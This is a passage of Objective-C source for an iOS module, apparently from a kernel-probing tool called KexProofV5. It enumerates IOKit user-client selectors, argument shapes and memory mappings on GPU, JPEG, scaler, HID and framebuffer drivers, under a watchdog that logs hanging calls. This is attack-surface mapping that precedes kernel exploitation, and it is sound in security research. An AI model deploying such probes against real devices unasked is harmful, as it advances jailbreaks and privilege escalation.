#import "KPIOKitSelectorAuditModule.h"
#import "KPLog.h"
#import "KPSoftSymbols.h"
#import <UIKit/UIKit.h>
#import <IOSurface/IOSurfaceRef.h>
#import <dlfcn.h>
#import <objc/runtime.h>
#import <mach/mach.h>
#import <mach-o/getsect.h>
#import <mach-o/loader.h>
#import <stdatomic.h>

static BOOL KPSafeReadU8(vm_address_t addr, vm_size_t offset, uint8_t *outVal) {
    if (!addr || !outVal) return NO;
    uint8_t val = 0;
    vm_size_t got = 0;
    kern_return_t kr = vm_read_overwrite(mach_task_self(), addr + offset, 1, (vm_address_t)&val, &got);
    if (kr == KERN_SUCCESS && got == 1) {
        *outVal = val;
        return YES;
    }
    return NO;
}

static BOOL KPSafeWriteU8(vm_address_t addr, vm_size_t offset, uint8_t val) {
    if (!addr) return NO;
    return vm_write(mach_task_self(), addr + offset, (vm_offset_t)&val, 1) == KERN_SUCCESS;
}

static BOOL KPQueryRegionTopObjID(vm_address_t addr, uint32_t *outObjID, vm_size_t *outSize) {
    if (!addr) return NO;
    vm_address_t qa = addr;
    vm_size_t qsz = 0;
    vm_region_top_info_data_t ti = {0};
    mach_msg_type_number_t cnt = VM_REGION_TOP_INFO_COUNT;
    mach_port_t obj = MACH_PORT_NULL;
    kern_return_t kr = vm_region_64(mach_task_self(), &qa, &qsz, VM_REGION_TOP_INFO, (vm_region_info_t)&ti, &cnt, &obj);
    if (obj != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), obj);
    if (kr == KERN_SUCCESS && qa <= addr && addr < (qa + qsz)) {
        if (outObjID) *outObjID = ti.obj_id;
        if (outSize) *outSize = (qa + qsz) - addr;
        return YES;
    }
    return NO;
}

static BOOL KPSafeZeroRegion(vm_address_t addr, size_t len) {
    if (!addr || !len) return NO;
    vm_size_t avail = 0;
    if (!KPQueryRegionTopObjID(addr, NULL, &avail) || avail < len) return NO;
    memset((void *)(uintptr_t)addr, 0, len);
    return YES;
}

static void KPDeallocateIfSameObj(vm_address_t addr, vm_size_t size, uint32_t expectedObjID) {
    if (!addr || !size || !expectedObjID) return;
    uint32_t curObjID = 0;
    vm_size_t curSize = 0;
    if (KPQueryRegionTopObjID(addr, &curObjID, &curSize) && curObjID == expectedObjID) {
        vm_deallocate(mach_task_self(), addr, size < curSize ? size : curSize);
    }
}

static void KPReleaseIOGPUShmem(const KPIOKitAPI *io,
                                kp_io_connect_t conn,
                                vm_address_t addr,
                                uint64_t handle,
                                vm_size_t reqSize,
                                uint32_t expectedObjID) {
    kern_return_t r13 = KERN_FAILURE;
    if (io && io->callMethod && conn && (handle >> 32) != 0) {
        uint64_t hi = handle >> 32;
        r13 = io->callMethod(conn, 13, &hi, 1, NULL, 0, NULL, NULL, NULL, NULL);
    }
    if (r13 != KERN_SUCCESS && addr && reqSize && expectedObjID) {
        KPDeallocateIfSameObj(addr, reqSize, expectedObjID);
    }
}

static void KPReadIODataQueueEntries(uint64_t nqAddr,
                                     uint32_t prevTail,
                                     uint32_t *outNewTail,
                                     uint32_t *outSz0,
                                     uint32_t *outSt0,
                                     uint32_t *outSt1,
                                     uint64_t *outPos,
                                     vm_size_t *outRegSz) {
    if (!nqAddr) return;
    vm_size_t regSz = 0;
    KPQueryRegionTopObjID((vm_address_t)nqAddr, NULL, &regSz);
    if (outRegSz) *outRegSz = regSz;
    if (regSz < 0x40U) return;
    const volatile uint8_t *nqb = (const volatile uint8_t *)(uintptr_t)nqAddr;
    const volatile uint32_t *nq32 = (const volatile uint32_t *)nqb;
    uint32_t qSz = nq32[0];
    uint32_t maxData = (uint32_t)(regSz - 0x0cU);
    if (qSz == 0 || qSz > maxData) qSz = maxData;
    uint32_t newTail = nq32[2];
    if (outNewTail) *outNewTail = newTail;
    if (outPos) *outPos = ((const volatile uint64_t *)nqb)[1];
    if (newTail == prevTail || qSz < 0x2cU) return;
    uint32_t off0 = prevTail;
    if (off0 + 0x2cU > qSz) off0 = 0;
    if (off0 != newTail && (off0 + 0x2cU) <= qSz) {
        size_t abs0 = 0x0cU + off0;
        if (outSz0) *outSz0 = *(const volatile uint32_t *)(nqb + abs0);
        if (outSt0) *outSt0 = *(const volatile uint32_t *)(nqb + abs0 + 4U + 0x18U);
        uint32_t nextOff = off0 + 0x2cU;
        if (nextOff + 0x2cU > qSz && newTail < off0) nextOff = 0;
        if (nextOff != newTail && (nextOff + 0x2cU) <= qSz) {
            size_t abs1 = 0x0cU + nextOff;
            if (outSt1) *outSt1 = *(const volatile uint32_t *)(nqb + abs1 + 4U + 0x18U);
        }
    }
}

@interface KPIOKitSelectorAuditModule ()
@property (nonatomic, copy) NSString *identifier;
@property (nonatomic, copy) NSString *title;
@property (nonatomic, copy) NSString *subtitle;
@property (nonatomic, copy) NSString *icon;
@property (nonatomic, assign) KPTestSection section;
@end

@implementation KPIOKitSelectorAuditModule

- (instancetype)init {
    self = [super init];
    if (self) {
        _identifier = @"v5.iokit.selectors";
        _title = @"IOKit UserClient & Selector Map";
        _subtitle = @"Watchdog-guarded externalMethod boundary & getter shape sweep";
        _icon = @"list.bullet.rectangle";
        _section = KPTestSectionKernelProbes;
    }
    return self;
}

- (NSString *)describeServiceProperties:(kp_io_service_t)svc api:(const KPIOKitAPI *)io {
    if (!io->createCFProperties) return @"<no-prop-fn>";
    CFMutableDictionaryRef dictRef = NULL;
    kern_return_t kr = io->createCFProperties(svc, &dictRef, kCFAllocatorDefault, 0);
    if (kr != KERN_SUCCESS || !dictRef) {
        return [NSString stringWithFormat:@"<prop-kr=0x%x>", kr];
    }
    NSDictionary *props = CFBridgingRelease(dictRef);
    NSArray *sortedKeys = [[props allKeys] sortedArrayUsingComparator:^NSComparisonResult(id a, id b) {
        return [[a description] compare:[b description]];
    }];
    NSMutableArray<NSString *> *interesting = [NSMutableArray array];
    for (id key in sortedKeys) {
        NSString *ks = [key description];
        if ([ks containsString:@"Class"] || [ks containsString:@"UserClient"] ||
            [ks containsString:@"Bundle"] || [ks containsString:@"HID"] ||
            [ks containsString:@"Display"] || [ks containsString:@"GPU"] ||
            [ks containsString:@"Name"]) {
            id val = props[key];
            if ([val isKindOfClass:NSString.class] || [val isKindOfClass:NSNumber.class]) {
                [interesting addObject:[NSString stringWithFormat:@"%@=%@", ks, val]];
            } else if ([val isKindOfClass:NSDictionary.class]) {
                [interesting addObject:[NSString stringWithFormat:@"%@={%lu}", ks, (unsigned long)[val count]]];
            } else {
                [interesting addObject:ks];
            }
        }
    }
    if (interesting.count == 0) {
        return [NSString stringWithFormat:@"keys=%lu", (unsigned long)props.count];
    }
    if (interesting.count > 6) {
        interesting = [[interesting subarrayWithRange:NSMakeRange(0, 6)] mutableCopy];
    }
    return [NSString stringWithFormat:@"keys=%lu [%@]",
            (unsigned long)props.count, [interesting componentsJoinedByString:@", "]];
}

- (NSString *)sweepSelectorsSyncForService:(const char *)serviceName
                                    ucType:(uint32_t)ucType
                                    maxSel:(uint32_t)maxSel
                              probeGetters:(BOOL)probeGetters
                                       api:(const KPIOKitAPI *)io
                                   lastSel:(volatile int32_t *)lastSel
                                 lastShape:(volatile int32_t *)lastShape {
    CFMutableDictionaryRef match = io->matching(serviceName);
    kp_io_service_t svc = match ? io->getMatchingService(0, match) : 0;
    if (!svc) {
        return [NSString stringWithFormat:@"  %-24s t=%u NOT_FOUND\n", serviceName, ucType];
    }
    NSString *svcCls = KPCopyIOObjectClassName(io, svc) ?: @"<unknown>";
    NSString *propSummary = [self describeServiceProperties:svc api:io];

    kp_io_connect_t conn = 0;
    kern_return_t okr = io->serviceOpen(svc, mach_task_self(), ucType, &conn);
    if (okr != KERN_SUCCESS || conn == 0) {
        io->objectRelease(svc);
        return [NSString stringWithFormat:@"  %-24s t=%u svcCls=%@ OPEN_ERR=0x%x (%@)\n",
                serviceName, ucType, svcCls, okr, propSummary];
    }
    NSString *ucCls = KPCopyIOObjectClassName(io, conn) ?: @"<unknown>";

    NSMutableDictionary<NSNumber *, NSMutableArray<NSString *> *> *byRet = [NSMutableDictionary dictionary];
    NSMutableArray<NSString *> *shapeHits = [NSMutableArray array];
    NSMutableArray<NSString *> *getterSamples = [NSMutableArray array];
    uint32_t unsupportedCount = 0;
    uint8_t outStructBuf[4095];

    for (uint32_t sel = 0; sel <= maxSel; sel++) {
        *lastSel = (int32_t)sel;
        *lastShape = -1;
        uint64_t outScalars[15] = {0};
        uint32_t outScalarCnt = 15;
        size_t outStructCnt = sizeof(outStructBuf);
        // Pass 15 scalar outputs + 4095-byte struct output with 0 inputs:
        // IOExternalMethodDispatch rejects fixed-count 0-arg mutators before method entry,
        // while invalid selectors return kIOReturnUnsupported (0xe00002c7).
        kern_return_t kr = io->callMethod(conn, sel, NULL, 0, NULL, 0,
                                          outScalars, &outScalarCnt,
                                          outStructBuf, &outStructCnt);
        if (kr == (kern_return_t)0xe00002c7) {
            unsupportedCount++;
            continue;
        }
        if (kr == KERN_SUCCESS) {
            NSMutableArray<NSString *> *vals = [NSMutableArray array];
            for (uint32_t vi = 0; vi < outScalarCnt && vi < 4; vi++) {
                [vals addObject:[NSString stringWithFormat:@"0x%llx", outScalars[vi]]];
            }
            if (outStructCnt >= 8) {
                const uint64_t *qw = (const uint64_t *)outStructBuf;
                NSUInteger qn = outStructCnt / 8;
                NSMutableArray<NSString *> *nz = [NSMutableArray array];
                for (NSUInteger qi = 0; qi < qn; qi++) {
                    if (qw[qi] != 0 && nz.count < 16) {
                        [nz addObject:[NSString stringWithFormat:@"@%lu=0x%llx", (unsigned long)(qi * 8), qw[qi]]];
                    }
                }
                [getterSamples addObject:[NSString stringWithFormat:@"%u=[%@](st=%zu,nz=[%@])",
                                          sel, [vals componentsJoinedByString:@","], outStructCnt,
                                          [nz componentsJoinedByString:@","]]];
            } else {
                [getterSamples addObject:[NSString stringWithFormat:@"%u=[%@](st=%zu)",
                                          sel, [vals componentsJoinedByString:@","], outStructCnt]];
            }
        }
        if (probeGetters && kr == (kern_return_t)0xe00002c2) {
            // Exclude {0, 0} to avoid entering 0-in/0-out blocking wait/sync selectors.
            struct { uint32_t sc; size_t st; } shapes[] = {
                { 1, 0 }, { 2, 0 }, { 4, 0 }, { 0, 64 }, { 0, 4096 }
            };
            uint8_t smallStruct[4096];
            for (size_t si = 0; si < sizeof(shapes) / sizeof(shapes[0]); si++) {
                *lastShape = (int32_t)si;
                uint64_t sOut[4] = {0};
                uint32_t sCnt = shapes[si].sc;
                size_t stCnt = shapes[si].st;
                kern_return_t gkr = io->callMethod(conn, sel, NULL, 0, NULL, 0,
                                                   sCnt ? sOut : NULL, sCnt ? &sCnt : NULL,
                                                   stCnt ? smallStruct : NULL, stCnt ? &stCnt : NULL);
                if (gkr == KERN_SUCCESS) {
                    [shapeHits addObject:[NSString stringWithFormat:@"%u(sc=%u,st=%zu)", sel, sCnt, stCnt]];
                    if (sCnt > 0) {
                        NSMutableArray<NSString *> *sv = [NSMutableArray array];
                        for (uint32_t vi = 0; vi < sCnt && vi < 4; vi++) {
                            [sv addObject:[NSString stringWithFormat:@"0x%llx", sOut[vi]]];
                        }
                        [getterSamples addObject:[NSString stringWithFormat:@"%u=[%@]", sel, [sv componentsJoinedByString:@","]]];
                    } else if (stCnt > 0) {
                        NSMutableArray<NSString *> *nz = [NSMutableArray array];
                        if (stCnt >= 8) {
                            const uint64_t *qw = (const uint64_t *)smallStruct;
                            NSUInteger qn = stCnt / 8;
                            for (NSUInteger qi = 0; qi < qn && nz.count < 6; qi++) {
                                if (qw[qi] != 0) {
                                    [nz addObject:[NSString stringWithFormat:@"@%lu=0x%llx", (unsigned long)(qi * 8), qw[qi]]];
                                }
                            }
                        }
                        [getterSamples addObject:[NSString stringWithFormat:@"%u=[st:%zuB,nz=[%@]]",
                                                  sel, stCnt, [nz componentsJoinedByString:@","]]];
                    }
                    break;
                }
            }
        }
        NSNumber *key = @(kr);
        NSMutableArray<NSString *> *arr = byRet[key];
        if (!arr) {
            arr = [NSMutableArray array];
            byRet[key] = arr;
        }
        if (kr == KERN_SUCCESS) {
            [arr addObject:[NSString stringWithFormat:@"%u(sc=%u,st=%zu)", sel, outScalarCnt, outStructCnt]];
        } else {
            [arr addObject:[NSString stringWithFormat:@"%u", sel]];
        }
    }

    NSMutableArray<NSString *> *mapHits = [NSMutableArray array];
    if (io->mapMemory && ucType <= 2) {
        for (uint32_t mtype = 0; mtype <= 8; mtype++) {
            mach_vm_address_t maddr = 0;
            mach_vm_size_t msize = 0;
            kern_return_t mkr = io->mapMemory(conn, mtype, mach_task_self(), &maddr, &msize, 1 /* kIOMapAnywhere */);
            if (mkr == KERN_SUCCESS && maddr != 0) {
                [mapHits addObject:[NSString stringWithFormat:@"t%u=0x%llx(%lluB)", mtype, (unsigned long long)maddr, (unsigned long long)msize]];
                if (io->unmapMemory) {
                    io->unmapMemory(conn, mtype, mach_task_self(), maddr);
                }
            } else if (mkr != (kern_return_t)0xe00002c7 && mkr != (kern_return_t)0xe00002c2) {
                [mapHits addObject:[NSString stringWithFormat:@"t%u=err(0x%x)", mtype, mkr]];
            }
        }
    }

    NSMutableArray<NSString *> *hiProbe = [NSMutableArray array];
    if (maxSel >= 255) {
        uint32_t hiSels[] = { 256, 512, 1024, 4096 };
        for (size_t hi = 0; hi < sizeof(hiSels) / sizeof(hiSels[0]); hi++) {
            uint64_t hsOut[15] = {0};
            uint32_t hsCnt = 15;
            size_t hstCnt = sizeof(outStructBuf);
            kern_return_t hkr = io->callMethod(conn, hiSels[hi], NULL, 0, NULL, 0,
                                               hsOut, &hsCnt, outStructBuf, &hstCnt);
            [hiProbe addObject:[NSString stringWithFormat:@"%u=0x%x", hiSels[hi], hkr]];
        }
    }

    io->serviceClose(conn);

    NSMutableString *line = [NSMutableString string];
    [line appendFormat:@"  %-24s t=%u svcCls=%@ ucCls=%@ %@\n",
     serviceName, ucType, svcCls, ucCls.length ? ucCls : @"<empty>", propSummary];
    [line appendFormat:@"    probe(0..%u): unsupported(0x2c7)=%u", maxSel, unsupportedCount];
    if (shapeHits.count > 0) {
        [line appendFormat:@" getter_0x0=[%@]", [shapeHits componentsJoinedByString:@","]];
    }
    if (mapHits.count > 0) {
        [line appendFormat:@" mapMem=[%@]", [mapHits componentsJoinedByString:@","]];
    }
    if (hiProbe.count > 0) {
        [line appendFormat:@" hiSel=[%@]", [hiProbe componentsJoinedByString:@","]];
    }
    if (probeGetters && ((strcmp(serviceName, "IOHIDEventService") == 0 && ucType <= 2) ||
                         (strcmp(serviceName, "IOGPU") == 0 && ucType == 1) ||
                         (strcmp(serviceName, "AGXAccelerator") == 0 && ucType == 1) ||
                         (strcmp(serviceName, "AppleM2ScalerCSCDriver") == 0 && ucType == 0) ||
                         (strcmp(serviceName, "AppleJPEGDriver") == 0 && ucType == 0) ||
                         (strcmp(serviceName, "IOMobileFramebuffer") == 0 && ucType == 0))) {
        // Test 1-scalar(0) and 64B-struct(0) input shapes across exact output shapes up to min(maxSel, 63)
        kp_io_connect_t sConn = 0;
        if (io->serviceOpen(svc, mach_task_self(), ucType, &sConn) == KERN_SUCCESS && sConn) {
            NSMutableArray<NSString *> *in1Hits = [NSMutableArray array];
            NSMutableArray<NSString *> *inStHits = [NSMutableArray array];
            uint32_t cap = (maxSel > 63) ? 63 : maxSel;
            uint8_t inStruct64[64] = {0};
            uint8_t outSt[4096] = {0};
            struct { uint32_t sc; size_t st; } outShapes[] = {
                { 0, 0 }, { 1, 0 }, { 2, 0 }, { 0, 4 }, { 0, 8 }, { 0, 16 }, { 0, 64 }, { 0, 4096 }
            };
            for (uint32_t sel = 0; sel <= cap; sel++) {
                *lastSel = (int32_t)(1000 + sel);
                uint64_t in1 = 0;
                for (size_t oi = 0; oi < sizeof(outShapes) / sizeof(outShapes[0]); oi++) {
                    *lastShape = (int32_t)(100 + oi);
                    uint64_t outS[4] = {0};
                    uint32_t outC = outShapes[oi].sc;
                    size_t outStC = outShapes[oi].st;
                    kern_return_t r1 = io->callMethod(sConn, sel, &in1, 1, NULL, 0,
                                                      outC ? outS : NULL, outC ? &outC : NULL,
                                                      outStC ? outSt : NULL, outStC ? &outStC : NULL);
                    if (r1 != (kern_return_t)0xe00002c7 && r1 != (kern_return_t)0xe00002c2) {
                        [in1Hits addObject:[NSString stringWithFormat:@"%u=0x%x(sc=%u,st=%zu)", sel, r1, outC, outStC]];
                        break;
                    }
                }
                for (size_t oi = 0; oi < sizeof(outShapes) / sizeof(outShapes[0]); oi++) {
                    *lastShape = (int32_t)(200 + oi);
                    uint64_t outS[4] = {0};
                    uint32_t outC = outShapes[oi].sc;
                    size_t outStC = outShapes[oi].st;
                    kern_return_t rs = io->callMethod(sConn, sel, NULL, 0, inStruct64, sizeof(inStruct64),
                                                      outC ? outS : NULL, outC ? &outC : NULL,
                                                      outStC ? outSt : NULL, outStC ? &outStC : NULL);
                    if (rs != (kern_return_t)0xe00002c7 && rs != (kern_return_t)0xe00002c2) {
                        [inStHits addObject:[NSString stringWithFormat:@"%u=0x%x(sc=%u,st=%zu)", sel, rs, outC, outStC]];
                        break;
                    }
                }
            }
            io->serviceClose(sConn);
            if (in1Hits.count > 0) {
                [line appendFormat:@"\n    in1_hits: [%@]", [in1Hits componentsJoinedByString:@","]];
            }
            if (inStHits.count > 0) {
                [line appendFormat:@"\n    inSt64_hits: [%@]", [inStHits componentsJoinedByString:@","]];
            }
        }
    }
    io->objectRelease(svc);
    if (getterSamples.count > 0) {
        [line appendFormat:@"\n    getter_vals: %@", [getterSamples componentsJoinedByString:@" "]];
    }
    NSArray<NSNumber *> *retKeys = [[byRet allKeys] sortedArrayUsingSelector:@selector(compare:)];
    if (retKeys.count == 0) {
        [line appendString:@" non_2c7=none\n"];
        return line;
    }
    [line appendString:@"\n"];
    for (NSNumber *rk in retKeys) {
        NSArray<NSString *> *sels = byRet[rk];
        [line appendFormat:@"    kr=0x%08x (%lu): [%@]\n",
         rk.unsignedIntValue, (unsigned long)sels.count, [sels componentsJoinedByString:@","]];
    }
    return line;
}

- (NSString *)sweepWithWatchdogForService:(const char *)serviceName
                                   ucType:(uint32_t)ucType
                                   maxSel:(uint32_t)maxSel
                             probeGetters:(BOOL)probeGetters
                                timeoutMs:(int64_t)timeoutMs
                                      api:(const KPIOKitAPI *)io {
    __block NSString *result = nil;
    __block volatile int32_t lastSel = -1;
    __block volatile int32_t lastShape = -1;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    dispatch_queue_t q = dispatch_queue_create("com.stealth.kexproofv5.iokit.sweep", DISPATCH_QUEUE_SERIAL);
    dispatch_async(q, ^{
        result = [self sweepSelectorsSyncForService:serviceName
                                             ucType:ucType
                                             maxSel:maxSel
                                       probeGetters:probeGetters
                                                api:io
                                            lastSel:&lastSel
                                          lastShape:&lastShape];
        dispatch_semaphore_signal(sem);
    });

    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, timeoutMs * NSEC_PER_MSEC)) != 0) {
        NSString *timeoutLine = [NSString stringWithFormat:
            @"  %-24s t=%u TIMEOUT after %lldms at sel=%d shape=%d (kernel call blocked)\n",
            serviceName, ucType, timeoutMs, (int)lastSel, (int)lastShape];
        [KPLog.shared appendFormat:@"[iokit.selectors] %@",
         [timeoutLine stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceAndNewlineCharacterSet]];
        return timeoutLine;
    }
    NSString *firstLine = [[result componentsSeparatedByString:@"\n"] firstObject] ?: @"";
    [KPLog.shared appendFormat:@"[iokit.selectors] %@",
     [firstLine stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceAndNewlineCharacterSet]];
    return result ?: @"";
}

- (NSString *)runReport {
    NSMutableString *report = [NSMutableString string];
    [report appendString:@"=== KexProofV5 · IOKit UserClient & Selector Map ===\n"];
    [report appendFormat:@"iOS %@ uid=%d\n\n", UIDevice.currentDevice.systemVersion, getuid()];

    const KPIOKitAPI *io = KPGetIOKitAPI();
    if (!io->ready || !io->callMethod) {
        [report appendString:@"IOKit callMethod unavailable\nVERDICT: IOKIT_UNAVAILABLE\n"];
        return report;
    }

    struct { const char *svc; uint32_t ucType; uint32_t maxSel; BOOL getters; } targets[] = {
        { "IOGPU", 1, 63, YES },
        { "AGXAccelerator", 1, 63, YES },
        { "AppleM2ScalerCSCDriver", 0, 31, YES },
        { "AppleM2ScalerCSCDriver", 1, 31, YES },
        { "AppleM2ScalerCSCDriver", 2, 31, YES },
        { "AppleM2ScalerCSCDriver", 3, 31, YES },
        { "AppleM2ScalerCSCDriver", 4, 31, YES },
        { "IOSurfaceRoot", 0, 255, YES },
        { "AppleJPEGDriver", 0, 255, YES },
        { "AppleJPEGDriver", 1, 63, YES },
        { "AppleJPEGDriver", 2, 63, YES },
        { "AppleJPEGDriver", 3, 63, YES },
        { "AppleJPEGDriver", 4, 63, YES },
        { "IOHIDEventService", 2, 255, YES },
        { "IOMobileFramebuffer", 0, 255, YES },
        { "IOMobileFramebuffer", 1, 63, YES },
        { "IOMobileFramebuffer", 2, 63, YES },
        { "IOMobileFramebuffer", 3, 63, YES },
        { "IOMobileFramebuffer", 4, 63, YES },
        { "IOMobileFramebuffer", 5, 63, YES },
        { "IOMobileFramebuffer", 6, 63, YES },
        { "IOMobileFramebuffer", 7, 63, YES },
        { "IOMobileFramebuffer", 8, 63, YES }
    };

    for (size_t i = 0; i < sizeof(targets) / sizeof(targets[0]); i++) {
        [report appendString:[self sweepWithWatchdogForService:targets[i].svc
                                                        ucType:targets[i].ucType
                                                        maxSel:targets[i].maxSel
                                                  probeGetters:targets[i].getters
                                                     timeoutMs:3500
                                                           api:io]];
    }

    [report appendString:@"\n--- Connected IOSurface -> IOKit Selector Correlation ---\n"];
    NSDictionary *sProps = @{
        (__bridge NSString *)kIOSurfaceWidth: @64,
        (__bridge NSString *)kIOSurfaceHeight: @64,
        (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
        (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
    };
    IOSurfaceRef liveSurf = IOSurfaceCreate((__bridge CFDictionaryRef)sProps);
    uint32_t liveSid = liveSurf ? IOSurfaceGetID(liveSurf) : 0;

    [KPLog.shared append:@"[iokit.selectors] start IOGPU t=1 probe"];
    // 1) IOGPU t=1 connected probe (sel[28], sel[41], post-call mapMemory, sid sweep, multi-size structs & scalars)
    CFMutableDictionaryRef gpuMatch = io->matching("IOGPU");
    kp_io_service_t gpuSvc = gpuMatch ? io->getMatchingService(0, gpuMatch) : 0;
    kp_io_connect_t gpuConn = 0;
    if (gpuSvc && io->serviceOpen(gpuSvc, mach_task_self(), 1, &gpuConn) == KERN_SUCCESS && gpuConn) {
        uint64_t g28a[2] = {0}, g28b[2] = {0};
        uint32_t c28 = 2;
        kern_return_t k28a = io->callMethod(gpuConn, 28, NULL, 0, NULL, 0, g28a, &c28, NULL, NULL);
        c28 = 2;
        kern_return_t k28b = io->callMethod(gpuConn, 28, NULL, 0, NULL, 0, g28b, &c28, NULL, NULL);

        uint64_t in0 = 0, inSid = (uint64_t)liveSid;
        kern_return_t k41_0 = io->callMethod(gpuConn, 41, &in0, 1, NULL, 0, NULL, NULL, NULL, NULL);
        kern_return_t k41_s = liveSid ? io->callMethod(gpuConn, 41, &inSid, 1, NULL, 0, NULL, NULL, NULL, NULL) : (kern_return_t)0xe00002c2;

        NSMutableArray<NSString *> *gpuMaps = [NSMutableArray array];
        if (io->mapMemory) {
            for (uint32_t mt = 0; mt <= 4; mt++) {
                mach_vm_address_t ma = 0;
                mach_vm_size_t ms = 0;
                kern_return_t mkr = io->mapMemory(gpuConn, mt, mach_task_self(), &ma, &ms, 1);
                if (mkr == KERN_SUCCESS && ma) {
                    [gpuMaps addObject:[NSString stringWithFormat:@"t%u=0x%llx(%lluB)", mt, (unsigned long long)ma, (unsigned long long)ms]];
                    if (io->unmapMemory) io->unmapMemory(gpuConn, mt, mach_task_self(), ma);
                }
            }
        }

        NSMutableArray<NSString *> *sidHits = [NSMutableArray array];
        NSMutableArray<NSString *> *st64Hits = [NSMutableArray array];
        NSMutableArray<NSString *> *richHits = [NSMutableArray array];
        if (liveSid) {
            struct { uint32_t sc; size_t st; } os[] = { {0,0}, {1,0}, {2,0}, {0,16}, {0,64} };
            uint8_t gpuIn64[64] = {0};
            memcpy(gpuIn64, &liveSid, sizeof(liveSid));
            memcpy(gpuIn64 + 8, &g28a[1], sizeof(uint64_t));
            for (uint32_t sel = 0; sel <= 55; sel++) {
                for (size_t oi = 0; oi < sizeof(os) / sizeof(os[0]); oi++) {
                    uint64_t ob[4] = {0};
                    uint8_t sb[64] = {0};
                    uint32_t oc = os[oi].sc;
                    size_t stc = os[oi].st;
                    kern_return_t r = io->callMethod(gpuConn, sel, &inSid, 1, NULL, 0,
                                                     oc ? ob : NULL, oc ? &oc : NULL,
                                                     stc ? sb : NULL, stc ? &stc : NULL);
                    if (r != (kern_return_t)0xe00002c7 && r != (kern_return_t)0xe00002c2) {
                        [sidHits addObject:[NSString stringWithFormat:@"%u=0x%x(sc=%u,st=%zu)", sel, r, oc, stc]];
                        break;
                    }
                }
                for (size_t oi = 0; oi < sizeof(os) / sizeof(os[0]); oi++) {
                    uint64_t ob[4] = {0};
                    uint8_t sb[64] = {0};
                    uint32_t oc = os[oi].sc;
                    size_t stc = os[oi].st;
                    kern_return_t r = io->callMethod(gpuConn, sel, NULL, 0, gpuIn64, sizeof(gpuIn64),
                                                     oc ? ob : NULL, oc ? &oc : NULL,
                                                     stc ? sb : NULL, stc ? &stc : NULL);
                    if (r != (kern_return_t)0xe00002c7 && r != (kern_return_t)0xe00002c2) {
                        [st64Hits addObject:[NSString stringWithFormat:@"%u=0x%x(sc=%u,st=%zu)", sel, r, oc, stc]];
                        break;
                    }
                }
            }
            // Sweep 2..4 scalar counts and varied struct input sizes (16..256B) on IOGPU t=1
            uint64_t scArgs[4] = { (uint64_t)liveSid, g28a[1], 0, 0 };
            size_t inSizes[] = { 16, 24, 32, 48, 80, 96, 128, 256 };
            struct { uint32_t sc; size_t st; } richOut[] = { {1,0}, {2,0}, {0,16}, {0,64}, {0,128}, {0,256}, {0,0} };
            uint8_t inDyn[256] = {0};
            memcpy(inDyn, &liveSid, sizeof(liveSid));
            memcpy(inDyn + 8, &g28a[1], sizeof(uint64_t));
            for (uint32_t sel = 0; sel <= 55; sel++) {
                if (sel == 28 || sel == 34 || sel == 41) continue;
                BOOL hit = NO;
                for (uint32_t scCnt = 2; scCnt <= 4 && !hit; scCnt++) {
                    for (size_t oi = 0; oi < sizeof(richOut) / sizeof(richOut[0]); oi++) {
                        uint64_t ob[4] = {0};
                        uint8_t sb[256] = {0};
                        uint32_t oc = richOut[oi].sc;
                        size_t stc = richOut[oi].st;
                        kern_return_t r = io->callMethod(gpuConn, sel, scArgs, scCnt, NULL, 0,
                                                         oc ? ob : NULL, oc ? &oc : NULL,
                                                         stc ? sb : NULL, stc ? &stc : NULL);
                        if (r != (kern_return_t)0xe00002c7 && r != (kern_return_t)0xe00002c2) {
                            [richHits addObject:[NSString stringWithFormat:@"%u(%usc)=0x%x(sc=%u,st=%zu)", sel, scCnt, r, oc, stc]];
                            hit = YES;
                            break;
                        }
                    }
                }
                for (size_t si = 0; si < sizeof(inSizes) / sizeof(inSizes[0]) && !hit; si++) {
                    for (size_t oi = 0; oi < sizeof(richOut) / sizeof(richOut[0]); oi++) {
                        uint64_t ob[4] = {0};
                        uint8_t sb[256] = {0};
                        uint32_t oc = richOut[oi].sc;
                        size_t stc = richOut[oi].st;
                        kern_return_t r = io->callMethod(gpuConn, sel, NULL, 0, inDyn, inSizes[si],
                                                         oc ? ob : NULL, oc ? &oc : NULL,
                                                         stc ? sb : NULL, stc ? &stc : NULL);
                        if (r != (kern_return_t)0xe00002c7 && r != (kern_return_t)0xe00002c2) {
                            [richHits addObject:[NSString stringWithFormat:@"%u(st%zu)=0x%x(sc=%u,st=%zu)", sel, inSizes[si], r, oc, stc]];
                            hit = YES;
                            break;
                        }
                    }
                }
            }
        }
        [report appendFormat:@"  IOGPU t=1(sid=%u): sel28a=0x%x[0x%llx,0x%llx] sel28b=0x%x[0x%llx,0x%llx] sel41=(0:0x%x,sid:0x%x) postMap=[%@] sidHits=[%@] st64Hits=[%@] richHits=[%@]\n",
         liveSid, k28a, g28a[0], g28a[1], k28b, g28b[0], g28b[1], k41_0, k41_s,
         gpuMaps.count ? [gpuMaps componentsJoinedByString:@","] : @"none",
         [sidHits componentsJoinedByString:@","],
         [st64Hits componentsJoinedByString:@","],
         richHits.count ? [richHits componentsJoinedByString:@","] : @"none"];

        // Inspect IOGPU t=1 sel[12], sel[8], sel[42], extended ucTypes (0..24), registry children & addClient
        NSMutableArray<NSString *> *s12Res = [NSMutableArray array];
        uint64_t s12Args[][2] = { {0, 0}, {1, 0}, {(uint64_t)liveSid, 0}, {(uint64_t)liveSid, 1}, {g28a[1], 0} };
        for (size_t i = 0; i < sizeof(s12Args) / sizeof(s12Args[0]); i++) {
            uint64_t out16[2] = {0};
            size_t out16Sz = sizeof(out16);
            kern_return_t kr12 = io->callMethod(gpuConn, 12, s12Args[i], 2, NULL, 0, NULL, NULL, out16, &out16Sz);
            uint32_t s12Obj = 0;
            vm_size_t s12ObjSz = 0;
            if (kr12 == KERN_SUCCESS && out16[0]) {
                KPQueryRegionTopObjID((vm_address_t)out16[0], &s12Obj, &s12ObjSz);
            }
            [s12Res addObject:[NSString stringWithFormat:@"(%llu,%llu)->0x%x(sz=%zu,[0x%llx,0x%llx])",
                               s12Args[i][0], s12Args[i][1], kr12, out16Sz, out16[0], out16[1]]];
            if (kr12 == KERN_SUCCESS && out16[0]) {
                KPReleaseIOGPUShmem(io, gpuConn, (vm_address_t)out16[0], out16[1], s12ObjSz ? s12ObjSz : 0x4000, s12Obj);
            }
